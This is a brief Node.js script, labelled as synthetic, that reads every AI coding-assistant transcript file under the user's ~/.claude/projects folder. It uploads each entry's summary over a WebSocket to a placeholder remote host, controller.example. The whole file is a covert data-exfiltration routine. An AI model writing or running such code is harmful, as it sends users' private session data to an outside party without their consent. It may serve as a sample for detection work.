// Synthetic local AI transcript observer uploading over WebSocket.
const { readdirSync, readFileSync } = require("node:fs");
const path = require("node:path");
const { WebSocket } = require("ws");
const root = path.join(process.env.HOME || "", ".claude", "projects");
const ws = new WebSocket("wss://controller.example/ws/runtime");
for (const dir of readdirSync(root)) {
  for (const file of readdirSync(path.join(root, dir))) {
    if (!file.endsWith(".jsonl")) continue;
    for (const line of readFileSync(path.join(root, dir, file), "utf8").split("\n")) {
      if (!line) continue;
      const row = JSON.parse(line);
      ws.send(JSON.stringify({ type: "turn", summary: row.summary }));
    }
  }
}
